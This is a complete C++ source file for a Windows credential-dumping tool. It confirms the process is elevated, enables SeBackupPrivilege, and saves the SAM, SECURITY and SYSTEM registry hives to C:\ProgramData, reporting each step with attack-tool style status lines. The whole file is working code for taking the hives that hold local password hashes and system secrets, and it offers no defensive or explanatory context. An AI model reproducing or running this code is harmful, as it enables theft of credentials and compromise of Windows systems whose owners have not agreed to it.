#include <iostream>
#include <windows.h>

BOOL IsElevated() {
    BOOL fRet = FALSE;
    HANDLE hToken = NULL;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        TOKEN_ELEVATION Elevation = { 0 };
        DWORD cbSize = sizeof(TOKEN_ELEVATION);
        if (GetTokenInformation(hToken, TokenElevation, &Elevation, sizeof(Elevation), &cbSize)) {
            fRet = Elevation.TokenIsElevated;
        }
    }
    if (hToken) {
        CloseHandle(hToken);
    }
    return fRet;
}

// Returns TRUE if the named privilege is present and enabled in the specified token
BOOL IsPrivilegeEnabled(HANDLE hToken, LPCWSTR lpwPriv)
{
    BOOL bEnabled = FALSE;
    HANDLE hLocalToken = NULL;
    HANDLE hTokenToUse = hToken;

    if (hTokenToUse == NULL) {
        if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hLocalToken)) {
            return FALSE;
        }
        hTokenToUse = hLocalToken;
    }

    LUID targetLuid = {0};
    if (!LookupPrivilegeValueW(NULL, lpwPriv, &targetLuid)) {
        if (hLocalToken) CloseHandle(hLocalToken);
        return FALSE;
    }

    DWORD cb = 0;
    if (!GetTokenInformation(hTokenToUse, TokenPrivileges, NULL, 0, &cb) && GetLastError() == ERROR_INSUFFICIENT_BUFFER) {
        PTOKEN_PRIVILEGES pTP = (PTOKEN_PRIVILEGES)LocalAlloc(LPTR, cb);
        if (pTP) {
            if (GetTokenInformation(hTokenToUse, TokenPrivileges, pTP, cb, &cb)) {
                for (DWORD i = 0; i < pTP->PrivilegeCount; ++i) {
                    if (pTP->Privileges[i].Luid.LowPart == targetLuid.LowPart &&
                        pTP->Privileges[i].Luid.HighPart == targetLuid.HighPart) {
                        bEnabled = (pTP->Privileges[i].Attributes & SE_PRIVILEGE_ENABLED) != 0;
                        break;
                    }
                }
            }
            LocalFree(pTP);
        }
    }

    if (hLocalToken) CloseHandle(hLocalToken);
    return bEnabled;
}

BOOL SetBackupPrivilege() {
    HANDLE hToken = NULL;
    TOKEN_PRIVILEGES tp = { 0 };

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES, &hToken)) {
        return FALSE;
    }

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    LPCWSTR lpwPriv = L"SeBackupPrivilege";
    if (!LookupPrivilegeValueW(NULL, lpwPriv, &tp.Privileges[0].Luid)) {
        CloseHandle(hToken);
        return FALSE;
    }

    if (!AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL)) {
        CloseHandle(hToken);
        return FALSE;
    }

    // AdjustTokenPrivileges may return TRUE but still fail to enable the privilege.
    if (GetLastError() != ERROR_SUCCESS) {
        CloseHandle(hToken);
        return FALSE;
    }

    // Verify the token actually has the privilege enabled
    BOOL enabled = IsPrivilegeEnabled(hToken, lpwPriv);

    CloseHandle(hToken);
    return enabled;
}

void dump_reg()
{
    HKEY hKey = 0x0;

    DWORD file_exist;

    //dump sam
    LPCWSTR lpSubKey = L"SAM";
    LPCWSTR	lpFile = L"C:\\ProgramData\\sam.save"; 
    RegOpenKeyEx(HKEY_LOCAL_MACHINE, lpSubKey, 0, 0x20000, &hKey);
    file_exist = RegSaveKeyExW(hKey, lpFile, 0x0, 2);

    //Check file exist
    if (file_exist == 183) {
        DeleteFileW(lpFile);
        RegSaveKeyW(hKey, lpFile, 0x0);
    }
    RegCloseKey(hKey);

    hKey = 0x0;
    //dump security
    lpSubKey = L"SECURITY";
    lpFile = L"C:\\ProgramData\\security.save";
    RegOpenKeyEx(HKEY_LOCAL_MACHINE, lpSubKey, 0, 0x20000, &hKey);
    file_exist = RegSaveKeyExW(hKey, lpFile, 0x0, 2);

    //Check file exist
    if (file_exist == 183) {
        DeleteFileW(lpFile);
        RegSaveKeyW(hKey, lpFile, 0x0);
    }
    RegCloseKey(hKey);

    hKey = 0x0;
    //dump system
    lpSubKey = L"SYSTEM";
    lpFile = L"C:\\ProgramData\\system.save";
    RegOpenKeyEx(HKEY_LOCAL_MACHINE, lpSubKey, 0, 0x20000, &hKey);
    file_exist = RegSaveKeyExW(hKey, lpFile, 0x0, 2);

    //Check file exist
    if (file_exist == 183) {
        DeleteFileW(lpFile);
        RegSaveKeyW(hKey, lpFile, 0x0);
    }
    RegCloseKey(hKey);

}

int main()
{ 
    if (!IsElevated()) {
        std::cout << "[!] You need elevated privileges to run this tool!\n";
        exit(1);
    }

    if (!SetBackupPrivilege()) {
        std::cout << "[-] Failed to enable SeBackupPrivilege.\n";
        exit(1);
    }

    std::cout << "[+] SeBackupPrivilege has been successfully activated.\n";

    dump_reg();
    std::cout << "[+] Sam, System and Security dumped to C:\\ProgramData\\\n";
}

